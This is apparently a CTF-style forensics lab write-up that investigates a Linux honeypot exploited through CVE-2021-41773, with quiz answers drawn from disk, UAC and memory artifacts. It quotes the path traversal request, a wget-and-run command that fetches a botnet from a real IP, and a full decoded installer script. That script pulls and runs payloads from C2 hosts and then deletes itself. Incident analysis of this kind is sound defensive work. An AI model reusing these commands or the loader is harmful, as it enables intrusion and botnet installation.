- Tags: #FTK-imager #UAC #volatility-linux 

Understand real-world Linux compromise via CVE-2021-41773 by analyzing disk, memory, and system artifacts to identify attacker techniques, persistence methods, and IOCs.
## Scenario

> This Ubuntu Linux honeypot was deployed in Azure in early October to monitor activities related to the exploitation of CVE-2021-41773.

> Initially, the system attracted a significant number of cryptocurrency miners. To mitigate this, a cron script was implemented to remove files named "kinsing" in the /tmp directory. This action was taken to prevent these miners from interfering so that more interesting activities could be observed.

> There are three key files available:  
> - **sdb.vhd.gz**: This file is a Virtual Hard Disk (VHD) of the main drive, obtained through an Azure disk snapshot.  
> - **ubuntu.20211208.mem.gz**: This file is a memory dump created using Lime.  
> - **uac.tgz**: This file contains the results of User Account Control (UAC) running on the system.

> The artifacts were collected in the following order: the drive was snapshotted first, followed by the memory dump, and finally, the UAC results were gathered.

## Questions & Answers

### File: sdb.vhd

Q1: There is a script that runs every minute to do cleanup. What is the name of the file?

Answer: `.remove.sh`

Directory: `var/spool/cron/crontabs`

![](../../../zimage/Pasted%20image%2020250810211946.png)

Q2: The script in **Q1** terminates processes associated with two Bitcoin miner malware files. What is the name of 1st malware file?

Answer: kinsing

- On `/root/.remove.sh`

![](../../../zimage/Pasted%20image%2020250810212611.png)

![](../../../zimage/Pasted%20image%2020250810212253.png)

Q3: The script changes the permissions for some files. What is their new permission?

Answer: 444

![](../../../zimage/Pasted%20image%2020250810212611.png)

Q4: What is the SHA256 of the botnet agent file?

Answer: 0e574fd30e806fe4298b3cbccb8d1089454f42f52892f87554325cb352646049

According to CVE, it is the vulnerability to Apache2 server by exploiting Path Traversal.

![](../../../zimage/Pasted%20image%2020250810221916.png)

- IP attacker: 176.10.99.200

- Change to bash shell => Gain access.
```
POST /cgi-bin/.%2e/.%2e/.../bin/sh
```

- According to Cyber Kill Chain, attacker will try to achieve Installation (Persistence) after Exploitation phase.
- To achieve it, attacker usually download a malicious file for consistent connection to C2 server, called botnet. 

![](../../../zimage/Pasted%20image%2020250811100117.png)

```
[Thu Nov 11 19:07:41.962142 2021] [cgi:error] [pid 804:tid 139978797401856] [client 141.135.85.36:51774] AH01215:
/bin/bash: line 1: `echo; wget -O dk86 http://138.197.206.223:80/wp-content/themes/twentysixteen/dk86; chmod +x dk86;
./dk86 &;': /bin/bash
```

- After gaining initial access, Attacker download `dk86` from 138.197.206.223  wordpress web server to `/tmp` => It is likely a botnet file.
- On `/var/tmp`

![](../../../zimage/Pasted%20image%2020250811104456.png)

![](../../../zimage/Pasted%20image%2020250811104445.png)

Q5: What is the name of the botnet in **Q4**?

Answer: tsunami

![](../../../zimage/Pasted%20image%2020250811104517.png)

Q6: What IP address matches the creation timestamp of the botnet agent file in **Q4**?

Answer: 141.135.85.36

![](../../../zimage/Pasted%20image%2020250811104857.png)

Q7: What URL did the attacker use to download the botnet agent?

Answer: `http://138.197.206.223:80/wp-content/themes/twentysixteen/dk86`

![](../../../zimage/Pasted%20image%2020250811104857.png)

Q8: What is the name of the file that the attacker downloaded to execute the malicious script and subsequently remove itself?

Answer: 

To find the file, the only solution: perform a detailed examination of the Apache error logs. We can filter out all legitimate IPv4 or use `strings` below.

```
strings .\error_log | Select-String "curl","wget"
```

![](../../../zimage/Pasted%20image%2020250811135345.png)

- After decoding script, it seems not to be enough.

![](../../../zimage/Pasted%20image%2020250811135415.png)

- As a result, I search again on FTK imager:

![](../../../zimage/Pasted%20image%2020250811135647.png)

- Decode base64:

```
PATH=/sbin:/bin:/usr/sbin:/usr/bin:/usr/local/bin;ipath='null'; for line in $(find /var/log -type d 2> /dev/null); do if [ -w $line ]; then ipath=$line; break; fi; done; if [ "$ipath" = "null" ]; then ipath=$(cat /etc/passwd | grep "^$(whoami)" | cut -d: -f6); for line in $(find $ipath -type d 2> /dev/null); do if [ -w $line ]; then ipath=$line; break; fi; done; if [ ! -w $ipath ]; then ipath='/var/tmp'; if [ ! -w $ipath ]; then ipath='/tmp'; fi; fi; fi; if [ ! "$(ps aux | grep -v grep | grep '.src.sh')" ]; then cd $ipath && if [ ! -d ".log/101068" ]; then i=101000;while [ $i -ne 101100 ]; do i=$(($i+1)); mkdir -p .log/$i/.spoollog; done && cd .log/101068/.spoollog && echo 'apache' > .pinfo && CURL="curl";DOM="rr.blueheaven.live";out=$(curl -s --connect-timeout 3 http://rr.blueheaven.live/1010/online.php -u client:%@123-456@% 2> /dev/null);enable=$(echo $out | awk '{split($0,a,","); print a[1]}');online=$(echo $out | awk '{split($0,a,","); print a[2]}'); if [ ! "$enable" -eq "1" -a ! "$online" -eq "1" ]; then ifaces=""; if [ "$(command -v ip 2> /dev/null)" ]; then ifaces=$(ip -4 -o a | cut -d ' ' -f 2,7 | cut -d '/' -f 1 | awk -F' ' '{print $1}' | tr '\n' ' ');  else if [ "$(command -v ifconfig 2> /dev/null)" ]; then ifaces=$(ifconfig -a | grep flags | awk '{split($0,a,":"); print a[1]}' | tr '\n' ' '); fi; fi; for eth in $ifaces; do out=$(curl -s --interface $eth --connect-timeout 3 http://116.203.212.184/1010/online.php -u client:%@123-456@% 2> /dev/null); enable=$(echo $out | awk '{split($0,a,","); print a[1]}'); online=$(echo $out | awk '{split($0,a,","); print a[2]}'); if [ "$enable" == "1" -a "$online" -eq "1" ]; then echo "$eth" > .interface; break; fi; done; fi; if [ -f ".interface" ]; then CURL="curl --interface "$(cat .interface 2> /dev/null); DOM="116.203.212.184"; fi; $CURL -s http://$DOM/1010/b64.php -u client:%@123-456@% --data-urlencode 's=UEFUSD0vc2JpbjovYmluOi91c3Ivc2JpbjovdXNyL2JpbjovdXNyL2xvY2FsL2JpbgpDVVJMPSJjdXJsIgpET009InJyLmJsdWVoZWF2ZW4ubGl2ZSIKCnBraWxsIC05IC1mICIuc3JjLnNoIgpwa2lsbCAtOSAtZiAicHByb3h5IgpvdXQ9JChjdXJsIC1zIC0tY29ubmVjdC10aW1lb3V0IDUgaHR0cDovL3JyLmJsdWVoZWF2ZW4ubGl2ZS8xMDEwL29ubGluZS5waHAgLXUgY2xpZW50OiVAMTIzLTQ1NkAlIDI+IC9kZXYvbnVsbCkKZW5hYmxlPSQoZWNobyAkb3V0IHwgYXdrICd7c3BsaXQoJDAsYSwiLCIpOyBwcmludCBhWzFdfScpCm9ubGluZT0kKGVjaG8gJG91dCB8IGF3ayAne3NwbGl0KCQwLGEsIiwiKTsgcHJpbnQgYVsyXX0nKQppZiBbICEgIiRlbmFibGUiIC1lcSAiMSIgLWEgISAiJG9ubGluZSIgLWVxICIxIiBdOyB0aGVuCglpZmFjZXM9IiIKCWlmIFsgIiQoY29tbWFuZCAtdiBpcCAyPiAvZGV2L251bGwpIiBdOyB0aGVuCgkJaWZhY2VzPSQoaXAgLTQgLW8gYSB8IGN1dCAtZCAnICcgLWYgMiw3IHwgY3V0IC1kICcvJyAtZiAxIHwgYXdrIC1GJyAnICd7cHJpbnQgJDF9JyB8IHRyICdcbicgJyAnKQoJZWxzZQoJCWlmIFsgIiQoY29tbWFuZCAtdiBpZmNvbmZpZyAyPiAvZGV2L251bGwpIiBdOyB0aGVuCgkJCWlmYWNlcz0kKGlmY29uZmlnIC1hIHwgZ3JlcCBmbGFncyB8IGF3ayAne3NwbGl0KCQwLGEsIjoiKTsgcHJpbnQgYVsxXX0nIHwgdHIgJ1xuJyAnICcpCgkJZmkKCWZpCglmb3IgZXRoIGluICRpZmFjZXM7IGRvCgkJb3V0PSQoY3VybCAtcyAtLWludGVyZmFjZSAkZXRoIC0tY29ubmVjdC10aW1lb3V0IDUgaHR0cDovLzExNi4yMDMuMjEyLjE4NC8xMDEwL29ubGluZS5waHAgLXUgY2xpZW50OiVAMTIzLTQ1NkAlIDI+IC9kZXYvbnVsbCkKCQllbmFibGU9JChlY2hvICRvdXQgfCBhd2sgJ3tzcGxpdCgkMCxhLCIsIik7IHByaW50IGFbMV19JykKCQlvbmxpbmU9JChlY2hvICRvdXQgfCBhd2sgJ3tzcGxpdCgkMCxhLCIsIik7IHByaW50IGFbMl19JykKCQlpZiBbICIkZW5hYmxlIiA9PSAiMSIgLWEgIiRvbmxpbmUiID09ICIxIiBdOyB0aGVuCgkJCWVjaG8gIiRldGgiID4gLmludGVyZmFjZQoJCQlicmVhawoJCWZpCglkb25lCmZpCgppZiBbIC1mICIuaW50ZXJmYWNlIiBdOyB0aGVuCglDVVJMPSJjdXJsIC0taW50ZXJmYWNlICIkKGNhdCAuaW50ZXJmYWNlIDI+IC9kZXYvbnVsbCkKCURPTT0iMTE2LjIwMy4yMTIuMTg0IgpmaQoKb3V0PSQoJENVUkwgLXMgaHR0cDovLyRET00vMTAxMC9zcmMucGhwIC11IGNsaWVudDolQDEyMy00NTZAJSAyPiAvZGV2L251bGwpCmVuYWJsZT0kKGVjaG8gJG91dCB8IGF3ayAne3NwbGl0KCQwLGEsIiwiKTsgcHJpbnQgYVsxXX0nKQpiYXNlPSQoZWNobyAkb3V0IHwgYXdrICd7c3BsaXQoJDAsYSwiLCIpOyBwcmludCBhWzJdfScpCmlmIFsgIiRlbmFibGUiIC1lcSAiMSIgXTsgdGhlbgoJcm0gLXJmIC5taW5pY29uZGEuc2ggLmFwaSAuaXBpZCAuc3BpZCAuY3Jvbi5zaCAuc3JjLnNoOyAkQ1VSTCAtcyBodHRwOi8vJERPTS8xMDEwL2I2NC5waHAgLXUgY2xpZW50OiVAMTIzLTQ1NkAlIC0tZGF0YS11cmxlbmNvZGUgInM9JGJhc2UiIC1vIC5zcmMuc2ggMj4gL2Rldi9udWxsICYmIGNobW9kICt4IC5zcmMuc2ggPiAvZGV2L251bGwgMj4mMQoJc2ggLnNyYy5zaCA+IC9kZXYvbnVsbCAyPiYxICYKZmkKcm0gLXJmIC5pbnN0YWxsCg==' -o .install; chmod +x .install; sh .install > /dev/null 2>&1 & echo 'Done'; else echo 'Already install. Started'; cd .log/101068/.spoollog && sh .cron.sh > /dev/null 2>&1 & fi; else echo 'Already install Running';fi
```

- Decode again:

```
PATH=/sbin:/bin:/usr/sbin:/usr/bin:/usr/local/bin
CURL="curl"
DOM="rr.blueheaven.live"

pkill -9 -f ".src.sh"
pkill -9 -f "pproxy"
out=$(curl -s --connect-timeout 5 http://rr.blueheaven.live/1010/online.php -u client:%@123-456@% 2> /dev/null)
enable=$(echo $out | awk '{split($0,a,","); print a[1]}')
online=$(echo $out | awk '{split($0,a,","); print a[2]}')
if [ ! "$enable" -eq "1" -a ! "$online" -eq "1" ]; then
	ifaces=""
	if [ "$(command -v ip 2> /dev/null)" ]; then
		ifaces=$(ip -4 -o a | cut -d ' ' -f 2,7 | cut -d '/' -f 1 | awk -F' ' '{print $1}' | tr '\n' ' ')
	else
		if [ "$(command -v ifconfig 2> /dev/null)" ]; then
			ifaces=$(ifconfig -a | grep flags | awk '{split($0,a,":"); print a[1]}' | tr '\n' ' ')
		fi
	fi
	for eth in $ifaces; do
		out=$(curl -s --interface $eth --connect-timeout 5 http://116.203.212.184/1010/online.php -u client:%@123-456@% 2> /dev/null)
		enable=$(echo $out | awk '{split($0,a,","); print a[1]}')
		online=$(echo $out | awk '{split($0,a,","); print a[2]}')
		if [ "$enable" == "1" -a "$online" == "1" ]; then
			echo "$eth" > .interface
			break
		fi
	done
fi

if [ -f ".interface" ]; then
	CURL="curl --interface "$(cat .interface 2> /dev/null)
	DOM="116.203.212.184"
fi

out=$($CURL -s http://$DOM/1010/src.php -u client:%@123-456@% 2> /dev/null)
enable=$(echo $out | awk '{split($0,a,","); print a[1]}')
base=$(echo $out | awk '{split($0,a,","); print a[2]}')
if [ "$enable" -eq "1" ]; then
	rm -rf .miniconda.sh .api .ipid .spid .cron.sh .src.sh; $CURL -s http://$DOM/1010/b64.php -u client:%@123-456@% --data-urlencode "s=$base" -o .src.sh 2> /dev/null && chmod +x .src.sh > /dev/null 2>&1
	sh .src.sh > /dev/null 2>&1 &
fi
rm -rf .install
```

In conclusion:

- Attacker move payload into `.install`
```
$CURL -s http://$DOM/1010/b64.php -u client:%@123-456@% --data-urlencode 's=<base64>' -o .install; chmod +x .install; sh .install
```

- In the payload, it contains `rm -rf`
```
rm -rf .install
```

=> After running `.install`, it deletes itself.

Q9: The attacker downloaded SH scripts. What are the names of these files?

Answer: `0_cron.sh,0_linux.sh,ap.sh`

```
strings .\error_log | Select-String "\.sh"
```

![](../../../zimage/Pasted%20image%2020250811113100.png)

---
### File: UAC

Q10: Two suspicious processes were running from a deleted directory. What are their PIDs?

Answer: `6388,20645`

- On `lsof_-nPl.txt`

![](../../../zimage/Pasted%20image%2020250811215126.png)

![](../../../zimage/Pasted%20image%2020250811214943.png)

- Process: `.spoollog`

Q11: What is the suspicious command line associated with the PID that ends with `45` in **Q10**?

Answer: `sh .src.sh`

- On `ps_auxwww.txt`

![](../../../zimage/Pasted%20image%2020250811221117.png)

Q12: UAC gathered some data from the second process in **Q10**. What is the remote IP address and remote port that was used in the attack?

Answer: `116.202.187.77:56590`

On `/proc/environ.txt`

![](../../../zimage/Pasted%20image%2020250811223051.png)

Q13: Which user was responsible for executing the command in **Q11**?

Answer: `daemon`

![](../../../zimage/Pasted%20image%2020250811221117.png)

Q14: Two suspicious shell processes were running from the **`tmp`** folder. What are their PIDs?

Answer: `15853,21785`

- On `lsof_-nPl.txt`

![](../../../zimage/Pasted%20image%2020250811225304.png)

![](../../../zimage/Pasted%20image%2020250811225241.png)

---
###  File: ubuntu.20211208.mem

Q15: What is the MAC address of the captured memory?

Answer: 00:22:48:26:3b:16

```
linux_config
```

![](../../../zimage/Pasted%20image%2020250811232929.png)

eth0 (primary network interface):
- IP Address: 10.0.0.4
- MAC Address: `00:22:48:26:3b:16`
- Promiscuous Mode: False

Q16: Based on Bash history. The attacker downloaded the SH script. What is the name of the file?

Answer: unk.sh

```
linux_bash
```

![](../../../zimage/Pasted%20image%2020250811233214.png)

---
## Summary

```ad-summary
By exploiting CVE related to Path Traversal, attacker gains initial access via `/bin/sh`, then download a botnet file with `curl`  or  `wget` for persistence and connection to C2 server.
```

